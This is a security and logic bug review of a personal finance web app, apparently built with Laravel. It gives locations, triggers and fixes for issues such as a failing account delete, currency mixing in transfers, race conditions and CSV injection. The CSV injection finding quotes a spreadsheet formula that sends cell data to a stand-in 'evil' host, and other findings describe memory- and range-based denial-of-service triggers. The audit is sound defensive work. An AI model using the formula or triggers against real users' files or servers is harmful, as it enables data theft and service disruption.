# Bug review

Logic and security bugs found in a full review of the web app on 2026-12-19, ordered by severity. Each item says where the bug is, how to trigger it, and the fix. Ticked items are fixed and were checked in the browser.

No cross-user data leak was found: every route model binding checks `user_id`, and every `exists` rule is scoped to the current user. The problems are data correctness, a broken account delete, and a few hardening gaps.

## High

### [x] 1. Deleting your account fails for every real user

- **Where**: `database/migrations/2026_12_14_070548_create_categories_table.php` (`category_id ... ->restrictOnDelete()`), `SettingsController::destroyProfile()`.
- **Trigger**: register (which creates nested default categories), then delete the account from settings. Deleting the user cascades to `categories`, and SQLite checks `RESTRICT` on the self-reference straight away, before the children are gone, so the delete fails with `FOREIGN KEY constraint failed`. I reproduced this in plain SQLite: with `RESTRICT` the cascade fails, and with `NO ACTION` it works. The test in `SettingsTest` passes only because its user has no categories.
- **Also**: `Auth::logout()` runs before `$user->delete()`, so the user is logged out, gets a 500 error, and the account is still there.
- **Fix**: change the self-reference to `noActionOnDelete()` (the default, which is checked at the end of the statement), or delete the user's data in order inside `destroyProfile`, in a `DB::transaction`, before logging out. Do the delete before `Auth::logout()`.

### [x] 2. A transfer between accounts in different currencies moves the same number in both

- **Where**: `TransactionController::saveTransfer()`, `StoreTransactionRequest` / `UpdateTransactionRequest` (`to_account_id`), the transaction form.
- **Trigger**: transfer 100 from a USD account to a BDT account. The USD account loses 100 USD and the BDT account gains 100 BDT. Balances, net worth and the header cash balance are all wrong after that.
- **Fix**: either check in validation that both accounts have the same currency (simplest), or add a `to_amount` field that is only shown when the currencies differ, and save it on the incoming side.

### [x] 3. Category and tag totals add different currencies together

- **Where**: `Category::totals()`, `Tag::totals()`, `resources/js/components/screens/categories/totals.tsx`.
- **Trigger**: put a 100 USD expense and a 100 BDT expense in one category. Its card shows "200" with no currency. Every other total in the app (dashboard, reports, budgets) is already grouped by `accounts.currency`.
- **Fix**: group by `accounts.currency`, return `array<currency, {income, expense}>` as decimal strings (not `round((float))`), and show one line per currency in `CategoryTotals`.

### [x] 18. Confirming, skipping or auto-creating a recurring transaction always fails

Found while testing #5.

- **Where**: `RecurringTransaction::occurrenceAfterNext()`, which declared `Illuminate\Support\Carbon` as its return type.
- **Trigger**: click Confirm or Skip on a due recurring transaction, or let `recurring-transactions:process` auto-create one. The model's dates are `CarbonImmutable` (`Date::use()` in `AppServiceProvider`), so the method throws a `TypeError` and the request fails with a 500.
- **Fix**: return `CarbonInterface`.

## Medium

### [x] 4. Creating a transaction can delete any of your other files

- **Where**: `TransactionController::store()` → `saveAttachments()`.
- **Trigger**: `StoreTransactionRequest` does not validate `remove_attachments`, but `saveAttachments()` reads `$request->array("remove_attachments")` and deletes every file with those ids that the user owns. A crafted POST to `transactions.store` can delete another transaction's attachments or an account or category logo. Other users' files are safe, because of the `user_id` filter.
- **Fix**: only remove attachments in `update()` (pass the validated list in), or limit the delete to the transaction's own files and the other side of its transfer, as `UpdateTransactionRequest` already does.

### [x] 5. Confirming a due recurring transaction twice creates two transactions

- **Where**: `RecurringTransactionController::confirm()` / `skip()`, `RecurringTransaction::confirm()`, and `ProcessRecurringTransactions` running at the same moment.
- **Trigger**: double-click "Confirm", or open two tabs. Both requests see `due_at !== null` and both call `createTransactionAndAdvance()`. The schedule moves forward twice and two transactions are saved.
- **Fix**: inside a transaction, `lockForUpdate()` the row again, check `due_at` and `next_on` again, then create. Or do a conditional update (`where id = ? and next_on = ?`) and only create the transaction if it changed a row. Disable the button while the request is running too.

### [x] 6. Spreadsheet formulas in exported CSVs (CSV injection)

- **Where**: `ExportController::download()`.
- **Trigger**: a description, account, category or tag name that starts with `=`, `+`, `-`, `@`, a tab or a carriage return is written as is. Imported bank statements carry merchant text you don't control, so a row like `=HYPERLINK("http://evil/?"&A1,"x")` can run when the export is opened in Excel or Sheets.
- **Fix**: put `'` in front of text cells that start with one of those characters. Leave the amount and date columns alone.

### [x] 7. Images with huge dimensions can exhaust memory

- **Where**: `File::saveUpload()` (logos are resized while the request runs), `GenerateFileThumbnail` (attachments go up to 20 MB).
- **Trigger**: a small PNG that says it is 30000×30000 pixels passes `image|max:1024` but needs gigabytes of memory to decode. That kills the request or the queue worker.
- **Fix**: add `dimensions:max_width=4000,max_height=4000` to the logo rules, and in `saveUpload` / `generateThumbnail` skip images whose `getimagesize()` width × height is over a limit.

### [x] 8. Tag names are matched without case in one place and with case in another

- **Where**: `StoreTagRequest` / `UpdateTagRequest` (`Rule::unique` checks case), `Transaction::syncTagNames()` (matches with `mb_strtolower`), and the `tags (user_id, name)` unique index.
- **Trigger**: create the tag "Eid" from the tags page, then "eid". Both are allowed. After that, typing "eid" on a transaction gives whichever one comes last in `keyBy`. The tag form also doesn't trim or collapse spaces, but `syncTagNames` does, so " Eid" and "Eid" can both exist.
- **Fix**: normalize the name the same way in both places (in `prepareForValidation`), and check uniqueness without case (`whereRaw('lower(name) = ?')`).

## Low

### [x] 9. Changing an account's currency changes the meaning of its history

- **Where**: `UpdateAccountRequest` (`currency` can always be changed).
- **Trigger**: an account with transactions switches from BDT to USD. Every past amount now counts as USD in balances, reports and budgets.
- **Fix**: don't allow changing `currency` once the account has transactions (or recurring transactions), as `destroy()` already does for deleting.

### [x] 10. Transactions can be created on archived accounts and categories

- **Where**: the `account_id` / `to_account_id` / `category_id` rules in the transaction and recurring requests. Imports already check `whereNull('archived_at')`.
- **Trigger**: post an archived account's id, or let a recurring transaction keep running on one. The transaction is saved, but every total, budget and report leaves out archived accounts, so it quietly goes missing.
- **Fix**: add `->whereNull('archived_at')` to the `exists` rules when creating. When editing, allow the value the transaction already has. Skip or pause recurring transactions whose account is archived.

### [x] 11. Recurring transactions in timezones behind UTC are up to a day late

- **Where**: `routes/console.php` (`recurring-transactions:process` runs `->daily()`, at 00:00 UTC).
- **Trigger**: a user in UTC−5 with `next_on` = today. At 00:00 UTC it is still yesterday for them, so `isDue()` is false. It only runs at the next midnight UTC, 19:00 their time.
- **Fix**: run it `->hourly()`. `isDue()` already uses each row's own timezone, so running it more often is safe.

### [x] 12. The daily net worth report has no limit on its date range

- **Where**: `NetWorthReportRequest`, `NetWorthReportController::netWorth()`.
- **Trigger**: `?interval=daily&from=0001-01-01` builds about 740,000 points for each currency in memory and sends them all back.
- **Fix**: add `after_or_equal:1970-01-01` (or similar) to `from`, and limit the daily interval to a range such as 2 years, switching to monthly when it's longer.

### [x] 13. Changing your password leaves other sessions logged in

- **Where**: `SettingsController::updatePassword()`, `ResetUserPassword`.
- **Trigger**: someone who stole a session or a remember-me cookie stays logged in after the password changes.
- **Fix**: call `Auth::logoutOtherDevices($request->password)` after updating, or add the `AuthenticateSession` middleware to the `web` group. Reset the `remember_token` in `ResetUserPassword`.

### [x] 14. Import files are left behind when the job is dropped

- **Where**: `ImportTransactions` (`$deleteWhenMissingModels = true`), `PruneFiles` (only looks in `files/`).
- **Trigger**: delete the account or user while an import is waiting in the queue. The job is dropped without running `failed()`, so `imports/{uuid}.csv` stays on disk forever.
- **Fix**: also prune `imports/*.csv` older than a day in `files:prune`.

### [x] 15. `files:prune` deletes every row of a type that isn't a class

- **Where**: `PruneFiles::pruneOrphanRows()`.
- **Trigger**: if `fileable_type` ever holds something other than a model class name (a morph map alias added later, or a model that was renamed), `is_subclass_of` is false and the query has no `whereNotIn`, so every file of that type is deleted.
- **Fix**: skip types that aren't classes and log a warning, instead of treating every row as an orphan.

### [x] 16. Smaller problems with CSV import amounts

- **Where**: `TransactionImport::parseAmount()`.
- `str_contains($value, '-')` makes any value with a hyphen negative, such as a range like `12-15`. Only treat a `-` before the first digit or after the last one as the sign.
- A single separator followed by exactly 3 digits is always read as a thousands separator, so `0.125` becomes `125.00`. Only do that when the whole part isn't `0`.

### [x] 17. Pages sorted by amount can repeat or skip rows

- **Where**: `TransactionController::index()` (`amount_desc` / `amount_asc`), `AttachmentController::index()` (`largest`, `name_asc`).
- **Trigger**: many rows with the same amount. Without a tie-breaker, SQL can order them differently on each page.
- **Fix**: add `->orderBy('id')` (or `occurred_at`) after the main sort.

## Not bugs, but worth knowing

- [x] Searches passed `%` and `_` straight into `whereLike`, so searching for `%` matched everything. Searches now use the `whereContains` / `orWhereContains` macros from `AppServiceProvider`, which escape `%`, `_` and `!` and ignore case on every database.
- [x] `Account::balance()` added up floats, while `User::balances()` uses `Decimal`. It now adds decimals too, so the account page and the accounts list always show the same balance.
- [x] `CategoryController` and `TagController` called `totals()` (and `descendantIds()`, one query per level) for every row, up to 100 × N queries. `Category::totalsFor()` and `Tag::totalsFor()` now get every total in one grouped query, and categories roll up to their parents in PHP.
- A budget is unique per `(category, period)`, as the budgets plan says, so a category can't have both a BDT and a USD monthly budget. Left as it is: changing it is a product decision and needs a migration.
- Archiving an account removes its history from every total and report. Left as it is: it is consistent, but users may not expect it.
